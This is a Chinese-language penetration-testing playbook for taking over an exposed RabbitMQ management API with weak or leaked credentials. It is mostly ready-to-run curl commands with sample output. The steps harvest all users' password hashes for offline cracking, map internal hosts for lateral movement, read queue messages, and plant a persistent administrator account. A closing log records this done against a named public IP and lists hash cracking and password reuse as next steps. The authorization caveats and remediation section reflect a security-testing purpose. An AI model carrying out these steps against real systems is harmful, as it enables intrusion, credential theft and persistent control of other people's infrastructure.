# RabbitMQ 管理插件（15672）公网暴露 + 弱口令 → 管理 API 全接管（读队列 + 写面创建管理员）

## 一句话
RabbitMQ management plugin 直接暴露在公网，凭据来自同栈配置泄露的弱口令或站点名派生的弱口令（默认用户名=站点名/品牌名，口令为可猜弱口令）。
HTTP Basic 即完成"登录"：`/api/whoami` 确认 `administrator` tag，`/api/overview` 回集群与总量，`/api/queues` 列全部队列与积压，
`/api/users` 明文回显全部账号的 `password_hash`（sha256+salt 方案，可离线爆破/跨环境复用），
`/api/connections` 暴露内部容器拓扑，`/api/queues/<vhost>/<queue>/get` 可实际取样消息。
若 `permissions` 为 `configure=.* write=.* read=.*`，写面同样打开：`PUT /api/users/<name>` 可在目标上落一个**持久化 administrator 账号**。

同类凭据来源通常是同栈应用的配置泄露：Vite dev server `?raw` 读 `.env`、容器 `/proc/1/environ`、`.env` 误提交到静态目录等。
拿到 `RABBITMQ_USER` / `RABBITMQ_PASSWORD` 后不必爆破，直接 Basic 认证。

## 前置条件
- `<HOST>:15672` 管理插件公网可达（`GET /api/overview` 返回 401 而不是 connection refused 即存在）
- 一组可用凭据（同栈 .env 泄露优先；否则用站点名派生小字典，注意限速）
- 需要**只读**操作时统一用 `ackmode=ack_requeue_true`，否则会吞掉业务消息
- 写面（创建用户/发布消息/清队列）**必须有明确授权**，且优先用可回滚的最小动作

## 复现

### 0) 探活
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://<HOST>:15672/api/overview
# 401 → 服务存在且需要认证（继续）
# 000 / connection refused → 15672 未对外开放，放弃
# 404 → 不是 management plugin 或前缀被改写
```

### 1) 确认身份与权限（决定能不能写）
```bash
U='<user>'; P='<REDACTED>'
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/whoami
```
```json
{"name":"<user>","tags":["administrator"],"is_internal_user":true}
```
```bash
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/definitions
# 关注 permissions[].configure/write/read，全为 ".*" 说明对全部 vhost 有全权
```
判据：`whoami` 200 且 `tags` 含 `administrator`，`permissions` 三项为 `.*` → 读写面均打开。

### 2) 登录 + 集群基线
```bash
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/overview
```
```json
{"management_version":"3.13.7","rabbitmq_version":"3.13.7","product_name":"RabbitMQ",
 "object_totals":{"consumers":5,"queues":8,"connections":8},
 "queue_totals":{"messages":651265,"messages_ready":...,"messages_unacknowledged":...}}
```
判据：**200 + `rabbitmq_version` + `object_totals`/`queue_totals`**。401 一律是凭据问题（不要连打，RabbitMQ 对失败登录有限速/短暂锁定）。

### 3) 枚举队列与积压
```bash
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/queues
```
返回 JSON 数组，每项含 `name` / `vhost` / `messages` / `message_bytes` / `consumers` / `arguments`。
典型队列名：`celery`、`default`、`transactions`、`celeryev.<uuid>`、`<uuid>` 等。某条 `messages=651265`、`consumers=0`
→ 积压且无人消费，通常意味着消费端已死或任务投递与实际消费者队列名不一致，是找"任务注入点"的入口，也是判断业务是否在跑的信号。

### 3b) 用户清单与口令哈希（提权/横向的关键一跳）
```bash
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/users
```
```json
[{"name":"<user>","tags":["administrator"],"password_hash":"GMJdPEgN..."},
 {"name":"ops_healthcheck","tags":["administrator"],"password_hash":"..."}]
```
- `password_hash` 是 `rabbit_password_hashing_sha256`（sha256 + salt）格式，比 bcrypt 便宜得多，**可离线高速爆破**；
  同一口令常被复用到同栈 DB/Redis/后台，拿到一个哈希往往换来多个入口。
- 多个 `administrator` 账号（业务主账号 + 监控/健康检查账号）是常见形态：健康检查账号口令往往最弱、轮换最慢，优先试。
- 账号清单本身可用于对齐 `/api/connections` 里的 `user` 字段，判断哪个账号在跑消费端。

### 4) 连接拓扑
```bash
curl -sS --noproxy '*' -u "$U:$P" http://<HOST>:15672/api/connections
```
每项含 `name`、`peer_host`、`peer_port`、`host`、`user`、`vhost`、`channels`。
价值：直接暴露内部容器名与网段（db/redis/web/worker 等），是横向移动的地图，不用扫。

### 5) 取样消息（只读）
```bash
curl -sS --noproxy '*' -u "$U:$P" -H 'Content-Type: application/json' \
  -X POST "http://<HOST>:15672/api/queues/%2F/<QUEUE>/get" \
  -d '{"count":2,"ackmode":"ack_requeue_true","encoding":"auto"}'
```
返回 `[{"payload":"{...}","properties":{...},"routing_key":"..."}]`。
`ackmode` 取值：`ack_requeue_true`（读后放回，默认选它）/ `ack_requeue_false`（读后不 requeue）/ `reject_requeue_true`。
**在做授权测试时只用 `ack_requeue_true`**，`count` 取 1–2，避免影响业务。

### 6) 写面验证：创建持久化管理员（需授权）
```bash
# 创建（判据：HTTP 201 Created）
curl -sS --noproxy '*' -u "$U:$P" -H 'Content-Type: application/json' \
  -X PUT "http://<HOST>:15672/api/users/<new_admin>" \
  -d '{"password":"<强口令>","tags":"administrator"}'
# 回读（判据：200 且 name=<new_admin>、tags 含 administrator）
curl -sS --noproxy '*' -u "<new_admin>:<强口令>" http://<HOST>:15672/api/whoami
```
为什么这一步重要：它证明漏洞不是"只读信息泄露"，而是**管理面完整接管**——攻击者可以自建不受原口令轮换影响的入口。
注意：`PUT /api/users/<已存在用户名>` 是覆盖语义，会把真实账号口令改掉，除非明确要做，否则只用新名字；验证完用
`DELETE /api/users/<new_admin>` 清掉自建账号。

## 判据汇总
| 现象 | 结论 |
|---|---|
| `/api/overview` 401（无凭据）→ 带凭据 200 + `rabbitmq_version` | 弱口令/泄露凭据可用，管理面接管成立 |
| `/api/whoami` 200 且 `tags` 含 `administrator` | 具备管理权限（可进一步评估写面） |
| `/api/definitions` 中 `configure/write/read = .*` | 对全部 vhost 读写全开 |
| `/api/queues` 200 返回数组 | 可枚举业务队列（即使为空也说明鉴权通过） |
| `/api/users` 200 且含 `password_hash` | 可拿到口令哈希离线爆破 / 复用到同栈其他服务 |
| `/get` 200 返回 payload | 可实际读取消息内容 → 影响从"看到拓扑"升级为"拿到业务数据" |
| `PUT /api/users/<new>` 201 + 新账号 `whoami` 200 | 持久化入口成立，管理面完全接管 |
| 401 | 凭据错；先确认 user/pass 是否被引号/换行污染，再考虑小字典（限速） |
| 200 但 queues 为空数组 | 连的不是业务 vhost：先 `/api/vhosts` 取 vhost 列表，再 `/api/queues/<url-encoded-vhost>` |
| 404 + `{"error":"Object Not Found"}` | 队列名或 vhost 编码错（默认 vhost 必须写 `%2F`） |
| 403 | 该用户没有 management tag / 权限不足（某些权限模型下可读 overview 但读不了 queues，也不能建用户） |
| PUT 返回 400 `{... for user ...}` | 该账号非 administrator 或缺 vhost 权限；换参数或止步 |
| PUT 返回 405 | 用了 POST；RabbitMQ 建用户是 `PUT /api/users/<name>` |

## 失败时的常见原因
1. **端口开着但不是 15672 管理面**：15672 是 HTTP 管理插件，5672 是 AMQP；打 5672 用 HTTP 会得到空响应。
2. **代理污染**：系统代理常把内网/裸 IP 请求拦成 502，务必 `--noproxy '*'`。
3. **把 `Basic` 头手写错**：用 `-u` 让 curl 生成，别手拼 base64（特殊字符/换行易错）。
4. **vhost 编码漏了**：默认 vhost 为 `/`，路径里必须 `%2F`，否则 404。
5. **破坏性操作**：`ackmode` 用了 `ack_requeue_false` 会吞消息；`DELETE /api/queues/.../contents` 会清空积压队列，属于业务影响，授权内也不要默认做。
6. **凭据来源已失效**：`.env` 可能已轮换；先重读泄露源确认，再考虑小字典（RabbitMQ 对连续失败登录有限速）。
7. **写面被关**：账号有 `administrator` tag 但 `permissions` 限定了 vhost，或不带 `/api/users` 权限，只能读不能建。

## 影响与收敛建议（写报告用）
- **数据面**：Celery 任务事件含 `task_id`/`args`/`result`，可能带玩家 ID、订单号、内部 URL；`transactions` 队列是交易事件。
- **凭据面**：`/api/users` 直接给出 `password_hash`，sha256 方案可离线爆破；同栈 DB/Redis/后台常复用同一口令。
- **持久化**：可自建 administrator 账号（实测 201 + whoami 200），原口令轮换后仍可登录。
- **完整性**：可向队列 publish 伪造任务（若 worker 不校验来源），或 purge/delete 队列造成任务丢失 → 业务中断（DoS）。
- **横向**：`/api/connections` 给出内部容器拓扑，可作为内网渗透地图。
- **收敛**：15672 只绑内网/加安全组；改掉默认与派生弱口令；`guest` 仅 localhost（默认已有，但镜像/自定义配置常被打开）；开启 TLS 与 per-vhost 权限；审计 `/api/users` 是否有异常账号。

## 追加验证记录（task#61 / finding_id=512，2026-11-08）
同一实例 `http://208.97.227.92:15672`，RabbitMQ 3.13.7，执行机 curl `--noproxy '*'` 直连，本文件主线之外的增量事实：
- 凭据直接以弱口令 Basic 命中（另一条已知获取路径是同主机 5173 Vite dev server 的 `/static/@fs/code/.env?raw` 泄露，用户名=品牌名，口令为弱口令，原值不落库）。
- `GET /api/whoami` → `{"name":"<user>","tags":["administrator"],"is_internal_user":true}`
- `GET /api/users` → 数组含 **2 个 administrator**：业务主账号 + `ops_healthcheck`，均回显 `password_hash`（`rabbit_password_hashing_sha256`，形如 `GMJdPEgN...`）
- `GET /api/queues` → **8 个队列**，其中一条 uuid 队列积压 **651265** 条（对比 task#56 快照的 6 队列 / 649809 条，说明上游仍在持续投递且无人消费）
- 无凭据 `GET /api/overview` → **401**（基线对照，用于排除"本来就免鉴权"）
- 结论：与既有条目同一漏洞、同一实例，本条为合并刷新，未新增独立条目；未在此实例执行提现/代付类写操作，也未尝试 `/api/users` 口令哈希的离线爆破与口令复用（下一步方向）。